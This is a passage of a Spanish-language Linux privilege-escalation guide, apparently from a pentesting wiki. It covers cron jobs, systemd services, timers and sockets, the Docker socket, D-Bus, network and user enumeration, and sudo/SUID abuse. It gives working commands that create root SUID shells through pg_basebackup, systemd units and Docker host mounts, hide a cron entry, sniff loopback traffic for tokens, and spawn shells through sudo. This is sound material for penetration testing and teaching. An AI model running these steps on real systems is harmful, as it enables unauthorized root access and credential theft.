Por ejemplo, para **supervisar cada 0,1 s durante 1 minuto**, **ordenar de menor a mayor por cantidad de ejecuciones** y eliminar los comandos que se hayan ejecutado más veces, puedes hacer lo siguiente:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**También puedes usar** [**pspy**](https://github.com/DominicBreuker/pspy/releases) (supervisa y muestra todos los procesos que se inician).

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>Copias de seguridad como root que conservan los bits de modo establecidos por el atacante (pg_basebackup)

Si un cron propiedad de root ejecuta `pg_basebackup` (o cualquier copia recursiva) sobre un directorio de base de datos en el que puedes escribir, puedes colocar un **binario SUID/SGID** que volverá a copiarse como **root:root** , con los mismos bits de modo, en el destino de la copia de seguridad.<sup>[[26]](#references)</sup>

Flujo de descubrimiento habitual (como usuario de base de datos con pocos privilegios):
- Usa `pspy` para detectar un cron de root que ejecuta algo como `/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/` cada minuto.
- Confirma que puedes escribir en el clúster de origen (p. ej., `/var/lib/postgresql/14/main`) y que el destino (`/opt/backups/current`) pasa a ser propiedad de root después de ejecutarse el trabajo.

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

Esto funciona porque `pg_basebackup` conserva los bits de modo de los archivos al copiar el clúster; cuando root lo ejecuta, los archivos de destino heredan **la propiedad de root y los bits SUID/SGID elegidos por el atacante**. Cualquier rutina similar de copia o copia de seguridad con privilegios que conserve los permisos y escriba en una ubicación ejecutable es vulnerable.

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>Trabajos cron invisibles

Es posible crear un trabajo cron **poniendo un retorno de carro después de un comentario** (sin carácter de salto de línea), y el trabajo cron funcionará. Ejemplo (observa el carácter de retorno de carro):

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

Para detectar este tipo de entrada encubierta, inspecciona los archivos cron con herramientas que muestren los caracteres de control:

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>Servicios

### <span class="translation-source-anchor" id="writable-service-files"></span>Archivos _.service_ con permisos de escritura

Comprueba si puedes escribir en algún archivo `.service`; si puedes, **podrías modificarlo** para que **ejecute** tu **puerta trasera cuando** el servicio se **inicie**, se **reinicie** o **detenga** (quizá tengas que esperar a que se reinicie la máquina).\
Por ejemplo, crea tu puerta trasera dentro del archivo .service con **`ExecStart=/tmp/script.sh`**

### <span class="translation-source-anchor" id="writable-service-binaries"></span>Binarios de servicios con permisos de escritura

Ten en cuenta que, si tienes **permisos de escritura sobre los binarios que ejecutan los servicios**, puedes sustituirlos por puertas traseras para que estas se ejecuten cuando se vuelvan a ejecutar los servicios.

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>PATH de systemd: rutas relativas

Puedes ver el PATH que usa **systemd** con:

```bash
systemctl show-environment
```

Si descubres que puedes **escribir** en alguna de las carpetas de la ruta, quizá puedas **escalar privilegios**. Debes buscar **rutas relativas utilizadas en los archivos de configuración de servicios** , como:

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

Luego, crea un **ejecutable** con el **mismo nombre que el binario de la ruta relativa** dentro de la carpeta del PATH de systemd en la que puedes escribir; cuando se solicite al servicio que ejecute la acción vulnerable (**Iniciar**, **Detener**, **Recargar**), se ejecutará tu **puerta trasera** (por lo general, los usuarios sin privilegios no pueden iniciar ni detener servicios, pero comprueba si puedes usar `sudo -l`).

**Obtén más información sobre los servicios con `man systemd.service`.**

## <span class="translation-source-anchor" id="timers"></span>**Temporizadores**

Los **temporizadores** son archivos de unidad de systemd cuyo nombre termina en `**.timer**` y que controlan archivos `**.service**` o eventos. Los **temporizadores** pueden usarse como alternativa a cron, ya que ofrecen compatibilidad integrada con eventos de calendario y eventos de tiempo monótono, y pueden ejecutarse de forma asíncrona.

Puedes enumerar todos los temporizadores con:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>Temporizadores modificables

Si puedes modificar un temporizador, puedes hacer que ejecute ciertas unidades de systemd.unit (como un `.service` o un `.target`).

```bash
Unit=backdoor.service
```

En la documentación puedes leer qué es la unidad:

> La unidad que se activará cuando transcurra este temporizador. El argumento es el nombre de una unidad cuyo sufijo no es «.timer». Si no se especifica, este valor toma por defecto un servicio que tiene el mismo nombre que la unidad del temporizador, salvo el sufijo. (Véase arriba). Se recomienda que el nombre de la unidad que se activa y el de la unidad del temporizador sean idénticos, salvo el sufijo.

Por lo tanto, para aprovechar este permiso, tendrías que:

- Encontrar alguna unidad de systemd (como un `.service`) que **ejecute un binario modificable**
- Encontrar alguna unidad de systemd que **ejecute una ruta relativa** y tener **permisos de escritura** sobre el **PATH de systemd** (para suplantar ese ejecutable)

**Obtén más información sobre los temporizadores con `man systemd.timer`.**

### <span class="translation-source-anchor" id="enabling-timer"></span>**Activar un temporizador**

Para activar un temporizador, necesitas privilegios de root y ejecutar:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

Ten en cuenta que el **temporizador** se **activa** al crear un enlace simbólico hacia él en `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer`

## Sockets

Los sockets de dominio Unix (UDS) permiten la **comunicación entre procesos** en el mismo equipo o en equipos distintos dentro de modelos cliente-servidor. Utilizan archivos de descriptor Unix estándar para la comunicación entre equipos y se configuran mediante archivos `.socket`.<sup>[[14]](#references)</sup>

Los sockets se pueden configurar mediante archivos `.socket`.

**Obtén más información sobre los sockets con `man systemd.socket`.** En este archivo se pueden configurar varios parámetros interesantes:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: Estas opciones son distintas, pero se utiliza una descripción general para **indicar dónde escuchará** el socket (la ruta del archivo de socket AF_UNIX, la dirección IPv4/6 o el número de puerto en el que escuchará, etc.)
- `Accept`: Acepta un argumento booleano. Si es **true**, se inicia una **instancia del servicio por cada conexión entrante** y solo se le pasa el socket de conexión. Si es **false**, los propios sockets de escucha se **pasan a la unidad de servicio iniciada**, y se inicia una sola unidad de servicio para todas las conexiones. Este valor se ignora en los sockets de datagramas y las FIFO, donde una única unidad de servicio gestiona incondicionalmente todo el tráfico entrante. **El valor predeterminado es false**. Por razones de rendimiento, se recomienda escribir los nuevos demonios de forma que sean compatibles con `Accept=no`.
- `ExecStartPre`, `ExecStartPost`: Aceptan una o más líneas de comandos que se **ejecutan antes** o **después** de que se **creen** y vinculen los **sockets**/FIFO de escucha, respectivamente. El primer elemento de la línea de comandos debe ser un nombre de archivo absoluto, seguido de los argumentos del proceso.
- `ExecStopPre`, `ExecStopPost`: **Comandos** adicionales que se **ejecutan antes** o **después** de que los **sockets**/FIFO de escucha se **cierren** y eliminen, respectivamente.
- `Service`: Especifica el nombre de la unidad de **servicio** que se debe **activar** cuando haya **tráfico entrante**. Este ajuste solo se permite para sockets con Accept=no. De forma predeterminada, se usa el servicio que tiene el mismo nombre que el socket (con el sufijo sustituido). En la mayoría de los casos, no debería ser necesario usar esta opción.

### <span class="translation-source-anchor" id="writable-socket-files"></span>Archivos .socket con permisos de escritura

Si encuentras un archivo `.socket` con **permisos de escritura** , puedes **añadir** al principio de la sección `[Socket]` algo como: `ExecStartPre=/home/kali/sys/backdoor` y la puerta trasera se ejecutará antes de que se cree el socket. Por lo tanto, **probablemente tendrás que esperar a que se reinicie la máquina.**\
_Ten en cuenta que el sistema debe estar usando la configuración de ese archivo de socket; de lo contrario, la puerta trasera no se ejecutará_

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>Activación de sockets + ruta de unidad con permisos de escritura (crear el servicio que falta)

Otra configuración incorrecta de gran impacto es:

- una unidad de socket con `Accept=no` y `Service=<name>.service`
- falta la unidad de servicio a la que se hace referencia
- un atacante puede escribir en `/etc/systemd/system` (u otra ruta de búsqueda de unidades)

En ese caso, el atacante puede crear `<name>.service` y, después, generar tráfico hacia el socket para que systemd cargue y ejecute el nuevo servicio como root.

Flujo rápido:

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>Sockets con permisos de escritura

Si **identificas algún socket con permisos de escritura** (_ahora hablamos de sockets Unix, no de archivos de configuración `.socket`_), entonces **puedes comunicarte** con ese socket y quizá explotar una vulnerabilidad.

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Enumerar sockets Unix

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>Conexión sin procesar

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**Ejemplo de explotación:**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>Sockets HTTP

Ten en cuenta que puede haber algunos **sockets que estén escuchando solicitudes HTTP** (_no me refiero a archivos .socket, sino a archivos que actúan como sockets Unix_). Puedes comprobarlo con:

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

Si el socket **responde a una solicitud HTTP** , puedes **comunicarte** con él y quizá **explotar alguna vulnerabilidad**.

### <span class="translation-source-anchor" id="writable-docker-socket"></span>Socket de Docker con permisos de escritura

El socket de Docker, que suele encontrarse en `/var/run/docker.sock`, es un archivo crítico que debe protegerse. De forma predeterminada, el usuario `root` y los miembros del grupo `docker` tienen permisos de escritura. Tener acceso de escritura a este socket puede provocar una escalada de privilegios. A continuación, se explica cómo hacerlo y se presentan métodos alternativos si la CLI de Docker no está disponible.

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Escalada de privilegios con la CLI de Docker**

Si tienes acceso de escritura al socket de Docker, puedes escalar privilegios con los siguientes comandos:<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

Estos comandos te permiten ejecutar un contenedor con acceso de nivel raíz al sistema de archivos del host.

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**Uso directo de la API de Docker**

Si la CLI de Docker no está disponible, aún se puede abusar del socket de Docker mediante HTTP sin procesar a través del socket Unix. El flujo más fiable es:

- crear un contenedor auxiliar de larga duración con el directorio raíz del host montado mediante bind
- iniciarlo
- crear una instancia de `exec` dentro de ese contenedor auxiliar
- iniciar la instancia de `exec` y leer la salida a través de la API

**Listar las imágenes de Docker**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**Crear e iniciar un contenedor auxiliar**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**Crear una instancia de exec**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**Iniciar la instancia de exec y leer la salida**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

Este patrón suele ser más robusto que intentar controlar `attach` manualmente con `socat` o `nc -U`. Una vez que puedas crear un contenedor auxiliar con `/:/host`, puedes usar instancias adicionales de `exec` para leer archivos como `/host/root/...`, añadir claves SSH en `/host/root/.ssh` o modificar archivos de inicio del host.

### <span class="translation-source-anchor" id="others"></span>Otros

Ten en cuenta que, si tienes permisos de escritura en el socket de Docker porque estás **dentro del grupo `docker`** , tienes [**más formas de escalar privilegios**](../../user-information/interesting-groups-linux-pe/index.html#docker-group). Si la [**API de Docker está escuchando en un puerto** , también podrías ponerla en peligro](../../../network-services-pentesting/2375-pentesting-docker.md#compromising).

Consulta **más formas de escapar de los contenedores o abusar de los entornos de ejecución de contenedores para escalar privilegios** en:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Escalada de privilegios con Containerd (ctr)

Si descubres que puedes usar el comando **`ctr`** , lee la siguiente página, ya que **es posible que puedas abusar de él para escalar privilegios**:


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>Escalada de privilegios con **RunC**

Si descubres que puedes usar el comando **`runc`** , lee la siguiente página, ya que **puede que puedas aprovecharlo para escalar privilegios**:


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Bus es un sofisticado **sistema de comunicación entre procesos (IPC)** que permite a las aplicaciones interactuar y compartir datos de manera eficiente. Diseñado teniendo en cuenta los sistemas Linux modernos, ofrece un marco sólido para distintas formas de comunicación entre aplicaciones.<sup>[[16]](#references)</sup>

El sistema es versátil y admite IPC básico que mejora el intercambio de datos entre procesos, de forma parecida a los **sockets de dominio UNIX mejorados**. Además, ayuda a difundir eventos o señales, lo que fomenta una integración fluida entre los componentes del sistema. Por ejemplo, una señal de un demonio Bluetooth que indique una llamada entrante puede hacer que un reproductor de música silencie el sonido, mejorando la experiencia del usuario. Además, D-Bus admite un sistema de objetos remotos que simplifica las solicitudes de servicios y las invocaciones de métodos entre aplicaciones, agilizando procesos que tradicionalmente eran complejos.

D-Bus funciona según un **modelo de permitir/denegar**, que administra los permisos de los mensajes (llamadas a métodos, emisiones de señales, etc.) según el efecto acumulativo de las reglas de políticas coincidentes. Estas políticas especifican las interacciones con el bus y pueden permitir la escalada de privilegios mediante la explotación de dichos permisos.

Se muestra un ejemplo de dicha política en `/etc/dbus-1/system.d/wpa_supplicant.conf`, que detalla los permisos del usuario root para poseer, enviar mensajes a y recibir mensajes de `fi.w1.wpa_supplicant1`.

Las políticas sin un usuario o grupo especificado se aplican de forma universal, mientras que las políticas del contexto «default» se aplican a todo lo que no esté contemplado por otras políticas específicas.

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**Aprende aquí a enumerar y explotar una comunicación D-Bus:**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**Red**

Siempre es interesante enumerar la red y averiguar la ubicación de la máquina.

### <span class="translation-source-anchor" id="generic-enumeration"></span>Enumeración general

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

Si una entrada activa de `/etc/inetd.conf` ejecuta GNU Inetutils `telnetd` como root, comprueba la versión del binario configurado y el servicio que escucha localmente, incluso si el puerto está enlazado solo a la interfaz de loopback. GNU Inetutils, desde la versión 1.9.3 hasta la 2.7, tenía una [vulnerabilidad que permitía omitir la autenticación de Telnet](https://seclists.org/oss-sec/2026/q1/89), mediante la cual el `USER` proporcionado por el cliente llegaba a `login -f` (CVE-2026-24061). Un proceso o una cadena de versión es un indicio; confirma el estado de los parches del proveedor y cuál es el demonio real antes de considerarlo expuesto. La [guía de Telnet](../../../network-services-pentesting/pentesting-telnet.md) ofrece más detalles.

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>Evaluación rápida del filtrado de salida

Si el host puede ejecutar comandos, pero fallan las conexiones de retorno, distingue rápidamente entre filtrado de DNS, transporte, proxy y rutas:

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>Puertos abiertos

Comprueba siempre los servicios de red que se ejecutan en la máquina y con los que no pudiste interactuar antes de acceder a ella:

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

Clasifica los servicios en escucha según la dirección de enlace:

- `0.0.0.0` / `[::]`: expuesto en todas las interfaces locales.
- `127.0.0.1` / `::1`: solo accesibles localmente (buenos candidatos para túneles/reenvío).
- IP internas específicas (p. ej., `10.x`, `172.16/12`, `192.168.x`, `fe80::`): normalmente solo son accesibles desde segmentos internos.

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>Flujo de trabajo para analizar servicios accesibles solo localmente

Cuando comprometes un host, los servicios vinculados a `127.0.0.1` suelen volverse accesibles por primera vez desde tu shell. Un flujo de trabajo local rápido es:

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>LinPEAS como escáner de red (modo solo de red)

Además de las comprobaciones locales de PE, linPEAS puede funcionar como un escáner de red especializado. Usa los binarios disponibles en `$PATH` (normalmente `fping`, `ping`, `nc`, `ncat`) y no instala herramientas.

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

Si pasas `-d`, `-p` o `-i` sin `-t`, linPEAS funciona como un escáner de red puro (omitiendo el resto de las comprobaciones de escalada de privilegios).

### <span class="translation-source-anchor" id="sniffing"></span>Análisis de tráfico

Comprueba si puedes capturar tráfico. Si puedes, quizá logres obtener algunas credenciales.

```
timeout 1 tcpdump
```

Comprobaciones prácticas rápidas:

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

Loopback (`lo`) es especialmente valioso en la fase posterior a la explotación porque muchos servicios solo internos exponen tokens/cookies/credenciales allí:

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

Captura ahora, analiza después:

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>Usuarios

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>Enumeración general

Comprueba **quién** eres, qué **privilegios** tienes, qué **usuarios** hay en el sistema, cuáles pueden **iniciar sesión** y cuáles tienen **privilegios de root:**

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>UID elevado

Algunas versiones de Linux se vieron afectadas por un error que permite a usuarios con **UID > INT_MAX** escalar privilegios. Más información: [aquí](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [aquí](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) y [aquí](https://twitter.com/paragonsec/status/1071152249529884674).<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
**Explotarlo** usando: **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>Grupos

Comprueba si eres **miembro de algún grupo** que pueda otorgarte privilegios de root:


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>Portapapeles

Comprueba si hay algo interesante en el portapapeles (si es posible)

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>Directiva de contraseñas

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>Contraseñas conocidas

Si **conoces alguna contraseña** del entorno, **prueba a iniciar sesión como cada usuario** con ella.

### <span class="translation-source-anchor" id="su-brute"></span>Fuerza bruta con su

Si no te importa generar mucho ruido y los binarios `su` y `timeout` están presentes en el equipo, puedes intentar forzar las contraseñas de los usuarios con [su-bruteforce](https://github.com/carlospolop/su-bruteforce).\
[**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) también intenta forzar las contraseñas de los usuarios con el parámetro `-a`.

## <span class="translation-source-anchor" id="writable-path-abuses"></span>Abusos de rutas $PATH escribibles

### <span class="translation-source-anchor" id="path-1"></span>$PATH

Si descubres que puedes **escribir en alguna carpeta de $PATH** , quizá puedas escalar privilegios **creando una puerta trasera en la carpeta escribible** con el nombre de algún comando que vaya a ejecutarse por otro usuario (idealmente, root) y que **no se cargue desde una carpeta situada antes** de tu carpeta escribible en $PATH.

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO y SUID

Es posible que tengas permiso para ejecutar algún comando con sudo o que este tenga activado el bit SUID. Compruébalo con:

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

Algunos **comandos inesperados permiten leer o escribir archivos, o incluso ejecutar un comando**.<sup>[[8]](#references)</sup> Por ejemplo:

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

La configuración de sudo podría permitir que un usuario ejecute ciertos comandos con los privilegios de otro usuario sin conocer su contraseña.

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

En este ejemplo, el usuario `demo` puede ejecutar `vim` como `root`; ahora es trivial obtener una shell añadiendo una clave SSH al directorio de root o llamando a `sh`.

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>Comparación sin comillas en Bash dentro de un script de sudo

En Bash, el lado derecho de `[[ "$protected" == $candidate ]]` es un patrón. Si un script de sudo con privilegios de root asigna `candidate` a partir de un archivo controlado por quien lo invoca, un valor como `prefix*` puede coincidir con el inicio de una cadena protegida. Las distintas rutas de éxito y error pueden revelar entonces un oráculo de prefijos. Pon comillas en el lado derecho (`[[ "$protected" == "$candidate" ]]`) cuando se pretenda una igualdad literal. Antes de considerar explotable una comparación sin comillas, revisa los argumentos reales de sudo, el origen de los datos de entrada y el comportamiento observable de las ramas. El [manual de GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html) define este comportamiento de los patrones.

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>Archivos de proyecto de PrusaSlicer ejecutados con sudo

Una concesión de sudo sin restricciones y con capacidad de root para `prusaslicer` o `prusa-slicer` merece revisarse si quien la invoca puede elegir el proyecto `.3mf` que se va a procesar. Un proyecto puede incluir un script de posprocesamiento que se ejecuta al exportar el G-code; los proyectos manipulados podrían ejecutar comandos en PrusaSlicer hasta la versión 2.6.1 ([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)). Confirma la regla de sudo efectiva, la versión del binario y los parches del proveedor, el origen del proyecto y si se ejecuta la ruta de exportación pertinente antes de concluir que se puede alcanzar el límite de privilegios. Un argumento de proyecto fijo o una política `NOEXEC` efectiva pueden cambiar el resultado. El mero hecho de encontrar el laminador instalado no demuestra que exista una vía para escalar privilegios.

### SETENV

Esta directiva permite al usuario **establecer una variable de entorno** al ejecutar algo:

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

Este ejemplo, **basado en la máquina Admirer de HTB**, era **vulnerable** al **secuestro de PYTHONPATH** para cargar una biblioteca Python arbitraria mientras se ejecutaba el script como root:

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>Envenenamiento de `__pycache__` / `.pyc` con permisos de escritura en importaciones de Python permitidas por sudo

Si un **script de Python permitido por sudo** importa un módulo cuyo directorio de paquete contiene un **`__pycache__` con permisos de escritura**, quizá puedas reemplazar el archivo `.pyc` almacenado en caché y ejecutar código como el usuario privilegiado en la siguiente importación.<sup>[[30]](#references)</sup>

- Por qué funciona:
  - CPython almacena las cachés de código de bytes en `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup>
  - El intérprete valida la **cabecera** (metadatos de número mágico y marca de tiempo/hash vinculados al código fuente) y luego ejecuta el objeto de código serializado almacenado después de esa cabecera.
  - Si puedes **eliminar y volver a crear** el archivo almacenado en caché porque el directorio permite escritura, aun así puedes reemplazar un archivo `.pyc` propiedad de root y sin permisos de escritura.
- Ruta típica:
  - `sudo -l` muestra un script o envoltorio de Python que puedes ejecutar como root.
  - Ese script importa un módulo local desde `/opt/app/`, `/usr/local/lib/...`, etc.
  - El directorio `__pycache__` del módulo importado permite la escritura por parte de tu usuario o de todos.

Enumeración rápida:

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

